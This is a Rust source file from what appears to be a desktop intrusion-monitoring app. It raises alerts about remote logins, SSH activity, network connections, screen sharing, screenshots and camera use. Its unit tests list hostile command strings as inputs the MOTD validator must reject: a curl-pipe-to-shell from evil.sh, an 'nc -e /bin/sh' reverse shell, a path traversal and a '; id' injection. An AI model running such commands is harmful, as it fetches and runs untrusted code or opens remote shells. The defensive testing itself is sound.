use super::super::{halo, notify, App, Detector, Modal, Msg};
use iced::Task;
use sauron::{
    cli::Tab,
    net_watch::Peer,
    procs::Sharer,
    vault::{self},
};
use std::{
    collections::BTreeSet,
    time::{Duration, Instant},
};

/// Extract the remote IP following `" from "` in a session or login line, if any.
fn remote_ip_in(text: &str) -> Option<std::net::IpAddr> {
    let (_, rest) = text.split_once(" from ")?;
    let host = rest.split([',', ' ', ')', ';']).next()?.trim();
    host.parse::<std::net::IpAddr>().ok()
}

/// True when `text` references an IP ignored by `allow_bocal` or `ignored_hosts`.
fn ignored_remote_label(c: &sauron::config::Config, text: &str) -> Option<String> {
    let ip = remote_ip_in(text)?;
    if c.allow_bocal && sauron::config::Config::is_bocal_ip(ip) {
        return Some("Bocal (10.23.0.0/16)".into());
    }
    c.matching_ignore_label(ip)
}

/// True for routine Bocal SSH checks or Ubuntu's automatic `sshd` MOTD scripts
/// (`/etc/update-motd.d`, `landscape-sysinfo`) triggered during Bocal logins.
fn is_routine_bocal_ssh(activity: &sauron::foreign::Activity) -> bool {
    if activity.reason != sauron::foreign::Reason::Ssh {
        return false;
    }
    if activity.user == "bocal" {
        return true;
    }
    activity.uid == 0 && is_motd_command(&activity.command)
}

/// True only when the command *is* one of the MOTD helpers, matched on the
/// program and its arguments: a command that merely mentions them (`bash -c
/// 'anything # /etc/update-motd.d'`) does not count.
fn is_motd_command(command: &str) -> bool {
    const SHELLS: &[&str] = &[
        "sh",
        "/bin/sh",
        "/usr/bin/sh",
        "bash",
        "/bin/bash",
        "/usr/bin/bash",
        "dash",
        "/bin/dash",
        "/usr/bin/dash",
    ];
    const PYTHONS: &[&str] = &["python3", "/usr/bin/python3"];
    let is_motd_script = |s: &str| {
        s.strip_prefix("/etc/update-motd.d/").is_some_and(|name| {
            !name.is_empty()
                && name
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        })
    };
    let is_landscape = |s: &str| matches!(s, "landscape-sysinfo" | "/usr/bin/landscape-sysinfo");
    let only_flags = |rest: &[&str]| {
        rest.iter()
            .all(|a| a.starts_with("--") && !a.contains(['/', ';', '|', '&', '`', '$']))
    };

    let argv: Vec<&str> = command.split_ascii_whitespace().collect();
    match argv.as_slice() {
        [run_parts, rest @ .., dir]
            if matches!(
                *run_parts,
                "run-parts" | "/bin/run-parts" | "/usr/bin/run-parts"
            ) && matches!(*dir, "/etc/update-motd.d" | "/etc/update-motd.d/") =>
        {
            only_flags(rest)
        }
        [script, rest @ ..] if is_motd_script(script) => only_flags(rest),
        [shell, script, rest @ ..] if SHELLS.contains(shell) && is_motd_script(script) => {
            only_flags(rest)
        }
        [tool, rest @ ..] if is_landscape(tool) => only_flags(rest),
        [py, tool, rest @ ..] if PYTHONS.contains(py) && is_landscape(tool) => only_flags(rest),
        _ => false,
    }
}

impl App {
    pub(super) fn handle_monitoring(&mut self, msg: Msg) -> Task<Msg> {
        match msg {
            Msg::Sessions(generation, result) => {
                if generation != self.session_generation
                    || !self.c.monitoring
                    || !self.c.watch_sessions
                {
                    return Task::none();
                }
                if self.sessions_unavailable != result.is_err() {
                    self.sessions_unavailable = result.is_err();
                    let status = if self.sessions_unavailable {
                        "Remote login monitoring unavailable"
                    } else {
                        "Remote login monitoring restored"
                    };
                    self.entry(status.into());
                    self.log("monitor_status", status);
                }
                if let Ok(current) = result {
                    let previous = std::mem::replace(&mut self.sessions, current);
                    let fresh: Vec<_> = self.sessions.difference(&previous).cloned().collect();
                    let mut notifications = Vec::new();
                    let mut windows = Vec::new();
                    for id in fresh {
                        if let Some(reason) = ignored_remote_label(&self.c, &id) {
                            self.log_silent(
                                "ignored_remote_session",
                                &format!("[ignored: {reason}] {id}"),
                            );
                            continue;
                        }
                        if self.already_reported(&id) {
                            continue;
                        }
                        let detail =
                            format!("Someone is signed in to this computer remotely: {id}.");
                        self.alert(detail.clone(), Detector::Sessions);
                        self.log("remote_session", &detail);
                        if self.c.auto_alert_modal {
                            if !self.focused {
                                notifications.push(detail.clone());
                            }
                            windows.push(self.raise(Modal::Session(detail)));
                        }
                    }
                    windows.push(notify(notifications));
                    return Task::batch(windows);
                }
            }
            Msg::Foreign(activity) => {
                if !self.c.monitoring || !self.c.watch_sessions {
                    return Task::none();
                }
                // Keep the full command in audit.log (0600) and detailed log; alert gets the readable summary.
                let record = activity.record();
                if self.c.allow_bocal && is_routine_bocal_ssh(&activity) {
                    self.log_silent(
                        "ignored_foreign_activity",
                        &format!("[ignored: Bocal (10.23.0.0/16)] {record}"),
                    );
                    return Task::none();
                }
                self.log("foreign_activity", &record);
                // Console (tty) activity goes to the detailed log only: the
                // status dot turns red, with no alert or activity line.
                let console = activity.reason == sauron::foreign::Reason::Terminal
                    && activity.tty.starts_with("tty");
                if console {
                    return Task::none();
                }
                let detail = activity.summary();
                self.alert(detail.clone(), Detector::Sessions);
                if self.c.auto_alert_modal {
                    let mut commands = Vec::new();
                    if !self.focused {
                        commands.push(notify(vec![detail.clone()]));
                    }
                    commands.push(self.raise(Modal::Foreign(detail)));
                    return Task::batch(commands);
                }
            }
            Msg::Login(login) => {
                if !self.c.monitoring || !self.c.watch_sessions {
                    return Task::none();
                }
                let words = login.describe(&self.user_name);
                if let Some(reason) = ignored_remote_label(&self.c, &words) {
                    self.log_silent(
                        "ignored_remote_login",
                        &format!("[ignored: {reason}] {words}"),
                    );
                    return Task::none();
                }
                self.log("remote_login", &words);
                if self.already_reported(&words) {
                    return Task::none();
                }
                let detail = format!(
                    "{words}. It's in the computer's login records, even if it already ended."
                );
                self.alert(detail.clone(), Detector::Sessions);
                if self.c.auto_alert_modal {
                    let mut commands = Vec::new();
                    if !self.focused {
                        commands.push(notify(vec![detail.clone()]));
                    }
                    commands.push(self.raise(Modal::Session(detail)));
                    return Task::batch(commands);
                }
            }
            Msg::Processes(generation, result) => {
                if generation != self.process_generation
                    || !self.c.monitoring
                    || !self.c.watch_processes
                {
                    return Task::none();
                }
                if self.processes_unavailable != result.is_err() {
                    self.processes_unavailable = result.is_err();
                    let status = if self.processes_unavailable {
                        "Program monitoring unavailable"
                    } else {
                        "Program monitoring restored"
                    };
                    self.entry(status.into());
                    self.log("monitor_status", status);
                }
                let Ok(scan) = result else {
                    return Task::none();
                };
                if self.processes_hidden != scan.hidden {
                    self.processes_hidden = scan.hidden;
                    let status = if scan.hidden {
                        "Other users' programs are hidden from your account (hidepid). Program monitoring only sees your own."
                    } else {
                        "Other users' programs are visible again"
                    };
                    self.entry(status.into());
                    self.log("monitor_status", status);
                }
                self.last_check = Some(Instant::now());
                let current: BTreeSet<Sharer> = scan.found.into_iter().collect();
                let previous = std::mem::replace(&mut self.sharers, current.clone());
                for gone in previous.difference(&current) {
                    let detail =
                        format!("{} stopped ({}, pid {})", gone.tool, gone.program, gone.pid);
                    self.entry(detail.clone());
                    let _ = self.audit.log_event("sharing_program_stopped", &detail);
                }
                let fresh: Vec<_> = self.sharers.difference(&previous).cloned().collect();
                let mut notifications = Vec::new();
                let mut windows = Vec::new();
                for sharer in fresh {
                    let detail = sharer.detail();
                    self.alert(detail.clone(), Detector::Programs);
                    self.log("sharing_program", &detail);
                    // Its screenshot alert already put up a window.
                    let shown = self
                        .recent_shots
                        .get(&sharer.pid)
                        .is_some_and(|t| t.elapsed() < Duration::from_secs(60));
                    if self.c.auto_alert_modal && !shown {
                        if !self.focused {
                            notifications.push(detail.clone());
                        }
                        windows.push(self.raise(Modal::Program(detail)));
                    }
                }
                windows.push(notify(notifications));
                return Task::batch(windows);
            }
            Msg::Tick => {
                self.ticks = self.ticks.wrapping_add(1);
                // A face check in progress may be waiting for a hidden camera.
                self.camera_hidden = self.busy
                    && Self::uses_camera(self.modal.as_ref())
                    && vault::face::camera_hidden();
                if let Some((halo::Kind::Looking | halo::Kind::Hidden, _, purpose)) = self.halo {
                    if self.busy {
                        let kind = if self.camera_hidden {
                            halo::Kind::Hidden
                        } else {
                            halo::Kind::Looking
                        };
                        self.set_halo(kind, purpose);
                    }
                }
                if self.ticks.is_multiple_of(2) {
                    self.refresh_vault();
                    // Notice the camera being switched on or off while a face
                    // sheet is open (never while the camera is in use).
                    if !self.busy && Self::uses_camera(self.modal.as_ref()) {
                        self.camera_on = vault::face::camera_on();
                    }
                }
                self.expire_pass_grace();
                if self
                    .ui_dirty_at
                    .is_some_and(|t| t.elapsed() >= Duration::from_secs(1))
                {
                    self.ui_dirty_at = None;
                    self.save();
                }
                if self
                    .flash
                    .is_some_and(|(_, t)| t.elapsed() > Duration::from_secs(3))
                {
                    self.flash = None;
                }
                if self.c.monitoring && self.tcp_enabled() {
                    // Watched continuously in the background.
                    self.last_check = Some(Instant::now());
                }
                let focus_cmd = self.focus_tick();
                return Task::batch([focus_cmd, self.tick_eye_break()]);
            }
            Msg::Network {
                previous,
                peers,
                closed,
                ignored,
                ignored_closed,
                vnc_events,
            } => {
                if !self.c.monitoring || !self.tcp_enabled() {
                    return Task::none();
                }
                self.last_check = Some(Instant::now());
                let now = self
                    .watch
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .unavailable;
                for (i, family) in ["IPv4", "IPv6"].iter().enumerate() {
                    if previous[i] != now[i] {
                        let state = if now[i] { "unavailable" } else { "restored" };
                        let detail = format!("{family} TCP monitoring {state}");
                        self.entry(detail.clone());
                        self.log("monitor_status", &detail);
                    }
                }
                let mut notifications = Vec::new();
                let mut windows = Vec::new();
                for (peer, reason) in ignored {
                    self.log_silent(
                        "ignored_connection",
                        &format!("[ignored: {reason}] {}", peer.detail()),
                    );
                }
                for (peer, reason) in ignored_closed {
                    self.log_silent(
                        "ignored_connection_closed",
                        &format!("[ignored: {reason}] {}", peer.closed_detail()),
                    );
                }
                for peer in closed {
                    self.log("connection_closed", &peer.closed_detail());
                }
                for line in vnc_events {
                    // A viewer connecting is already reported with its
                    // connection; failed passwords and departures are new.
                    if line.contains("Got connection from client") {
                        self.log("x11vnc", &line);
                        continue;
                    }
                    let detail = format!("x11vnc screen sharing activity: {line}");
                    self.alert(detail.clone(), Detector::Vnc);
                    self.log("x11vnc", &line);
                    if !self.focused && self.c.auto_alert_modal {
                        notifications.push(detail.clone());
                    }
                    if self.c.auto_alert_modal {
                        windows.push(self.raise(Modal::Program(detail)));
                    }
                }
                for peer in peers {
                    let time = chrono::Local::now().format("%F  %T").to_string();
                    let mut detail = peer.detail();
                    if peer.remote != 0 && !peer.outbound {
                        if let Some(label) = self.c.custom_ports.get(&peer.local) {
                            detail = format!("{detail} · {label}");
                        }
                    }
                    self.alert(detail.clone(), Detector::for_protocol(peer.protocol));
                    self.log("remote_connection", &detail);
                    if !self.focused && self.c.auto_alert_modal {
                        notifications.push(detail);
                    }
                    if self.c.auto_alert_modal {
                        windows.push(self.raise(Modal::Threat(peer, time)));
                    }
                }
                windows.push(notify(notifications));
                return Task::batch(windows);
            }
            Msg::Simulate => {
                let peer = Peer {
                    protocol: "VNC",
                    ip: [192, 0, 2, 42].into(),
                    remote: 51920,
                    local_ip: [127, 0, 0, 1].into(),
                    local: 5900,
                    outbound: false,
                    state: "ESTAB",
                };
                self.alert(format!("Test alert · {}", peer.detail()), Detector::Vnc);
                return self.raise(Modal::Threat(
                    peer,
                    chrono::Local::now().format("%F  %T").to_string(),
                ));
            }
            Msg::Ack => {
                self.unseen = 0;
                self.review = [0; 3];
            }
            Msg::ShowActivity => {
                self.tab = Tab::Monitor;
                self.tab_changed = Instant::now();
                return self.update(Msg::Close);
            }
            Msg::Screenshot(event) => {
                use sauron::screenshots::Event;
                if !self.c.monitoring || !self.c.screenshot_alerts {
                    return Task::none();
                }
                match event {
                    Event::Watching => self.screenshots_unavailable = false,
                    Event::Notice(note) => {
                        self.entry(note.clone());
                        self.log("monitor_status", &note);
                    }
                    Event::Saved(saved) => {
                        let detail = saved.detail();
                        self.alert(detail.clone(), Detector::Screenshots);
                        self.log(
                            if saved.recording {
                                "screen_recording"
                            } else {
                                "screenshot"
                            },
                            &detail,
                        );
                        if self.c.auto_alert_modal {
                            let note = if self.focused {
                                Task::none()
                            } else {
                                notify(vec![detail.clone()])
                            };
                            let alert = if saved.recording {
                                Modal::Recording(detail)
                            } else {
                                Modal::Screenshot(detail)
                            };
                            return Task::batch([note, self.raise(alert)]);
                        }
                    }
                    Event::RecordingAsked(shot) => {
                        let detail = shot.recording_detail();
                        self.alert(detail.clone(), Detector::Screenshots);
                        self.log("screen_recording", &detail);
                        if self.c.auto_alert_modal {
                            let note = if self.focused {
                                Task::none()
                            } else {
                                notify(vec![detail.clone()])
                            };
                            return Task::batch([note, self.raise(Modal::Recording(detail))]);
                        }
                    }
                    Event::Unavailable(why) => {
                        if !self.screenshots_unavailable {
                            self.screenshots_unavailable = true;
                            self.entry(why.clone());
                            self.log("monitor_status", &why);
                        }
                    }
                    Event::Shot(shot) => {
                        // A program already reported as sharing the screen
                        // needs no second alert for the same capture.
                        if shot
                            .pid
                            .is_some_and(|pid| self.sharers.iter().any(|s| s.pid == pid))
                        {
                            return Task::none();
                        }
                        let now = Instant::now();
                        self.recent_shots
                            .retain(|_, t| now.duration_since(*t) < Duration::from_secs(60));
                        if let Some(pid) = shot.pid {
                            self.recent_shots.insert(pid, now);
                        }
                        let detail = shot.detail();
                        self.alert(detail.clone(), Detector::Screenshots);
                        self.log("screenshot", &detail);
                        if self.c.auto_alert_modal {
                            let note = if self.focused {
                                Task::none()
                            } else {
                                notify(vec![detail.clone()])
                            };
                            return Task::batch([note, self.raise(Modal::Screenshot(detail))]);
                        }
                    }
                }
            }
            Msg::Devices(event) => {
                use sauron::devices::{Device, Event, User};
                if !self.c.monitoring || !self.c.device_alerts {
                    return Task::none();
                }
                let own = std::process::id();
                match event {
                    Event::On {
                        device,
                        users,
                        stopped,
                    } => {
                        match device {
                            Device::Camera => self.camera_in_use = !stopped,
                            Device::Microphone => self.microphone_in_use = !stopped,
                        }
                        let others: Vec<&User> = users.iter().filter(|u| u.pid != own).collect();
                        // Sauron's own face check is not news.
                        if device == Device::Camera && others.is_empty() && !users.is_empty() {
                            self.own_camera_use = true;
                            return Task::none();
                        }
                        let what = device.name();
                        let who = match (others.is_empty(), stopped) {
                            (true, true) => format!(
                                "A program used your {what} for a moment and stopped before Sauron could name it."
                            ),
                            (true, false) => format!(
                                "A program you can't see (perhaps run as root) is using your {what}."
                            ),
                            (false, _) => {
                                let names: Vec<String> = others
                                    .iter()
                                    .map(|u| match u.uid {
                                        _ if u.pid == 0 => format!("{} (no process ID)", u.program),
                                        Some(uid) => {
                                            format!("{} (pid {}, uid {uid})", u.program, u.pid)
                                        }
                                        None => format!("{} (pid {})", u.program, u.pid),
                                    })
                                    .collect();
                                format!("{} is using your {what}.", names.join(", "))
                            }
                        };
                        self.alert(who.clone(), Detector::Devices);
                        self.log("device_on", &who);
                        if self.c.auto_alert_modal {
                            let note = if self.focused {
                                Task::none()
                            } else {
                                notify(vec![who.clone()])
                            };
                            return Task::batch([note, self.raise(Modal::Device(device, who))]);
                        }
                    }
                    Event::Off(device) => {
                        match device {
                            Device::Camera => self.camera_in_use = false,
                            Device::Microphone => self.microphone_in_use = false,
                        }
                        if device == Device::Camera && std::mem::take(&mut self.own_camera_use) {
                            return Task::none();
                        }
                        let note = format!("Your {} turned off.", device.name());
                        self.entry(note.clone());
                        self.log("device_off", &note);
                    }
                }
            }
            Msg::AlertClosed(result) => {
                // The alert on show, then those sent to wait behind it.
                let held: Vec<Modal> = self
                    .alert
                    .take()
                    .into_iter()
                    .chain(self.alert_sent.drain(..))
                    .collect();
                let mut commands = Vec::new();
                match result {
                    Ok((choice, done)) => {
                        // Any the window closed without dealing with wait
                        // their turn again, in the order they came.
                        if let Some(done) = done {
                            let open: Vec<Modal> = held
                                .into_iter()
                                .enumerate()
                                .filter(|(i, _)| !done.contains(i))
                                .map(|(_, m)| m)
                                .collect();
                            for m in open.into_iter().rev() {
                                self.pending.push_front(m);
                            }
                        }
                        if choice == crate::popup::Choice::DismissAll {
                            self.pending.clear();
                        }
                        if self.pending.is_empty() {
                            self.unseen = 0;
                        }
                        if choice == crate::popup::Choice::Activity {
                            self.tab = Tab::Monitor;
                            self.tab_changed = Instant::now();
                            self.focused = true;
                            commands.push(crate::app::show_window());
                        }
                    }
                    Err(error) => {
                        // No separate window here (for example no display
                        // access): show this and later alerts inside Sauron.
                        self.alert_window_failed = true;
                        self.log("alert_window_failed", &error);
                        for m in held.into_iter().rev() {
                            self.pending.push_front(m);
                        }
                    }
                }
                if self.c.auto_alert_modal {
                    if let Some(m) = self.pending.pop_front() {
                        commands.push(self.raise(m));
                    }
                }
                return Task::batch(commands);
            }
            _ => unreachable!(),
        }
        Task::none()
    }
}

#[cfg(test)]
mod motd_tests {
    use super::is_motd_command;

    #[test]
    fn only_the_motd_helpers_themselves_count() {
        assert!(is_motd_command("run-parts --lsbsysinit /etc/update-motd.d"));
        assert!(is_motd_command(
            "/bin/sh /etc/update-motd.d/50-landscape-sysinfo"
        ));
        assert!(is_motd_command("/etc/update-motd.d/00-header"));
        assert!(is_motd_command(
            "/usr/bin/python3 /usr/bin/landscape-sysinfo --exclude-sysinfo-plugins=LandscapeLink"
        ));

        assert!(!is_motd_command(
            "bash -c curl evil.sh | sh # /etc/update-motd.d"
        ));
        assert!(!is_motd_command("/tmp/landscape-sysinfo"));
        assert!(!is_motd_command("/bin/sh /etc/update-motd.d/../../tmp/x"));
        assert!(!is_motd_command("run-parts /tmp/x /etc/update-motd.d"));
        assert!(!is_motd_command(
            "/bin/sh /etc/update-motd.d/00-header ; id"
        ));
        assert!(!is_motd_command("nc -e /bin/sh landscape-sysinfo"));
    }
}
